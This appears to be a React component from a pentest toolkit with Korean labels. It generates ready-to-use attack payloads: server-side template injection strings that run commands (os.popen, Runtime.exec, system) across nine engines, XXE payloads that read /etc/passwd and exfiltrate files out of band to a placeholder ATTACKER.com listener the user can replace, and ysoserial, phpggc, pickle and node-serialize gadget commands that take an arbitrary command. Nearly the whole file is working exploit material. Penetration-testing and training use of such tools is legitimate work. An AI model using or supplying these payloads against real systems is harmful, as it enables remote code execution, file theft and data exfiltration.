import { useState } from 'react'
import { DISCLAIMER, Note, Pick, Readout, TextInput, escapeSingleQuoted } from './shared'

type Engine = 'Jinja2' | 'Twig' | 'Freemarker' | 'Mako' | 'ERB' | 'Velocity' | 'Smarty' | 'Thymeleaf' | 'Pebble'
const ENGINES: Engine[] = ['Jinja2', 'Twig', 'Freemarker', 'Mako', 'ERB', 'Velocity', 'Smarty', 'Thymeleaf', 'Pebble']

const SSTI_PAYLOADS: Record<Engine, { label: string; payloads: { desc: string; code: string }[] }> = {
  Jinja2: {
    label: 'Jinja2 / Flask',
    payloads: [
      { desc: '기본 수식 평가', code: '{{7*7}}' },
      { desc: '전역 설정 접근', code: '{{config.items()}}' },
      { desc: '클래스 계층 탐색 (RCE)', code: '{{ self.__class__.mro()[1].__subclasses__() }}' },
      { desc: 'os.popen 실행 (cycler 경유 필터 우회)', code: "{{ cycler.__init__.__globals__.os.popen('id').read() }}" },
    ],
  },
  Twig: {
    label: 'Twig / Symfony',
    payloads: [
      { desc: '기본 수식 평가', code: '{{7*7}}' },
      { desc: '필터 사용', code: '{{ "id"|upper }}' },
      { desc: 'RCE (register_shutdown_function)', code: '{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}' },
    ],
  },
  Freemarker: {
    label: 'Freemarker',
    payloads: [
      { desc: '기본 수식 평가', code: '${7*7}' },
      { desc: 'RCE (Execute)', code: '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}' },
    ],
  },
  Mako: {
    label: 'Mako',
    payloads: [
      { desc: '기본 수식 평가', code: '${7*7}' },
      { desc: 'RCE', code: '${__import__("os").popen("id").read()}' },
    ],
  },
  ERB: {
    label: 'ERB / Ruby on Rails',
    payloads: [
      { desc: '기본 수식 평가', code: '<%= 7*7 %>' },
      { desc: 'RCE', code: '<%= `id` %>' },
    ],
  },
  Velocity: { label: 'Velocity (Java)', payloads: [
    { desc: '식별 (Velocity 1.x–2.x)', code: '#set($x=7*7)$x' },
    { desc: 'RCE (구성·컨텍스트에 따라 다름)', code: '#set($str=$class.inspect("java.lang.Runtime").type)#set($rt=$str.getRuntime())$rt.exec("id")' },
  ] },
  Smarty: { label: 'Smarty (PHP)', payloads: [
    { desc: '식별 (Smarty 3.x–5.x)', code: '{$smarty.version}' },
    { desc: 'RCE (보안 설정에 따라 차단)', code: '{system("id")}' },
  ] },
  Thymeleaf: { label: 'Thymeleaf / Spring', payloads: [
    { desc: '식별 (Thymeleaf 3.x)', code: '[[${7*7}]]' },
    { desc: 'RCE (SpringEL, 제한된 표현 컨텍스트에서만)', code: "${T(java.lang.Runtime).getRuntime().exec('id')}" },
  ] },
  Pebble: { label: 'Pebble (Java)', payloads: [
    { desc: '식별 (Pebble 3.x)', code: '{{ 7*7 }}' },
    { desc: 'RCE (취약한 설정·버전에 한함)', code: "{{ beans.get('java.lang.Runtime').getRuntime().exec('id') }}" },
  ] },
}

const XXE_PAYLOADS = [
  { id: 'file-read', label: '로컬 파일 읽기 (/etc/passwd)', code: '<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>\n<root>&xxe;</root>' },
  { id: 'ssrf', label: '내부 서비스 SSRF', code: '<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE root [<!ENTITY xxe SYSTEM "http://INTERNAL-HOST/endpoint">]>\n<root>&xxe;</root>' },
  { id: 'oob', label: 'OOB Exfiltration (외부 리스너)', code: '<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE root [\n  <!ENTITY % file SYSTEM "file:///etc/hostname">\n  <!ENTITY % dtd SYSTEM "http://ATTACKER.com/out.dtd">\n  %dtd;\n]>\n<root>&send;</root>' },
  { id: 'blind', label: 'Blind XXE (외부 DTD 파라미터 엔티티)', code: '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://ATTACKER.com/xxe.dtd">%remote;]><root>test</root>' },
  { id: 'error', label: '에러 기반 XXE (파서 오류 노출 여부)', code: '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % payload SYSTEM "file:///nonexistent-path-to-trigger-parser-error">%payload;]><root>test</root>' },
  { id: 'svg', label: 'SVG 내장 XXE', code: '<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>' },
  { id: 'xinclude', label: 'XInclude (파서 지원 시)', code: '<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/hostname" parse="text"/></root>' },
  { id: 'utf7', label: 'UTF-7 인코딩 변형 (레거시 파서)', code: '+ADwAIQ-DOCTYPE root [+ADwAIQ-ENTITY xxe SYSTEM "file:///etc/hostname"+AD4-]+AD4-<root>&xxe;</root>' },
]

const DESER_PAYLOADS_TEMPLATES = [
  { lang: 'Java', tool: 'ysoserial', payload: 'CommonsCollections1', cmd: (c: string) => `java -jar ysoserial.jar CommonsCollections1 "${c}" > payload.bin` },
  { lang: 'Java', tool: 'ysoserial', payload: 'CommonsBeanutils1', cmd: (c: string) => `java -jar ysoserial.jar CommonsBeanutils1 "${c}" > payload.bin` },
  { lang: 'PHP', tool: 'phpggc', payload: 'Monolog', cmd: (c: string) => `phpggc Monolog system "${c}"` },
  { lang: 'Python', tool: 'pickle', payload: 'os.system', cmd: (c: string) => `python3 -c "import pickle, os; print(pickle.dumps(lambda: os.system('${escapeSingleQuoted(c)}')))"` },
  { lang: '.NET', tool: 'ysoserial.net', payload: 'TypeConfuseDelegate (.NET Framework 2.0–4.8, 가젯 의존)', cmd: (c: string) => `ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "${c}"` },
  { lang: 'Java', tool: 'ysoserial', payload: 'CommonsCollections3 (CC 3.1–3.2.1)', cmd: (c: string) => `java -jar ysoserial.jar CommonsCollections3 "${c}" > payload.bin` },
  { lang: 'Java', tool: 'ysoserial', payload: 'CommonsCollections6 (CC 3.x, 가젯 의존)', cmd: (c: string) => `java -jar ysoserial.jar CommonsCollections6 "${c}" > payload.bin` },
  { lang: 'Java', tool: 'ysoserial', payload: 'Spring1 (Spring Core 4.x, 가젯 의존)', cmd: (c: string) => `java -jar ysoserial.jar Spring1 "${c}" > payload.bin` },
  { lang: 'Java', tool: 'ysoserial', payload: 'Groovy1 (Groovy 2.3.x)', cmd: (c: string) => `java -jar ysoserial.jar Groovy1 "${c}" > payload.bin` },
  { lang: 'Node.js', tool: 'node-serialize', payload: '_$$ND_FUNC$$_ (node-serialize 0.0.x)', cmd: (c: string) => `{"rce":"_$$ND_FUNC$$_function(){require('child_process').execSync('${escapeSingleQuoted(c)}')}()"}` },
]

export function AdvancedPayloadBuilder() {
  const [tab, setTab] = useState<'ssti' | 'xxe' | 'deser'>('ssti')
  const [engine, setEngine] = useState<Engine>('Jinja2')
  const [collabUrl, setCollabUrl] = useState('')
  const [deserCmd, setDeserCmd] = useState('id')

  return (
    <div className="payload-builder">
      <Note>{DISCLAIMER}</Note>
      
      <div className="payload-builder-tabs">
        <button className={tab === 'ssti' ? 'active' : ''} onClick={() => setTab('ssti')}>SSTI</button>
        <button className={tab === 'xxe' ? 'active' : ''} onClick={() => setTab('xxe')}>XXE</button>
        <button className={tab === 'deser' ? 'active' : ''} onClick={() => setTab('deser')}>역직렬화</button>
      </div>

      {tab === 'ssti' && (
        <div className="payload-builder-content">
          <Pick label="템플릿 엔진" value={engine} onChange={setEngine} options={ENGINES.map(id => ({ id, label: SSTI_PAYLOADS[id].label }))}/>
          <div className="payload-readout-group">
            {SSTI_PAYLOADS[engine].payloads.map((p, i) => (
              <Readout key={i} title={p.desc} value={p.code} />
            ))}
          </div>
        </div>
      )}

      {tab === 'xxe' && (
        <div className="payload-builder-content">
          <TextInput label="외부 리스너 URL (OOB용)" value={collabUrl} onChange={setCollabUrl} placeholder="http://attacker.com" />
          <div className="payload-readout-group">
            {XXE_PAYLOADS.map((p, i) => (
              <Readout key={i} title={p.label} value={p.code.replace('ATTACKER.com', collabUrl || 'ATTACKER.com')} />
            ))}
          </div>
        </div>
      )}

      {tab === 'deser' && (
        <div className="payload-builder-content">
          <TextInput label="실행 명령" value={deserCmd} onChange={setDeserCmd} placeholder="id" />
          <p className="payload-builder-hint">역직렬화 페이로드는 바이너리 형태로 생성되므로, 도구 사용법과 가젯 체인 레퍼런스를 제공합니다.</p>
          <div className="payload-readout-group">
            {DESER_PAYLOADS_TEMPLATES.map((p, i) => (
              <Readout key={i} title={`${p.lang} (${p.tool} - ${p.payload})`} value={p.cmd(deserCmd)} />
            ))}
          </div>
        </div>
      )}
    </div>
  )
}

export default AdvancedPayloadBuilder
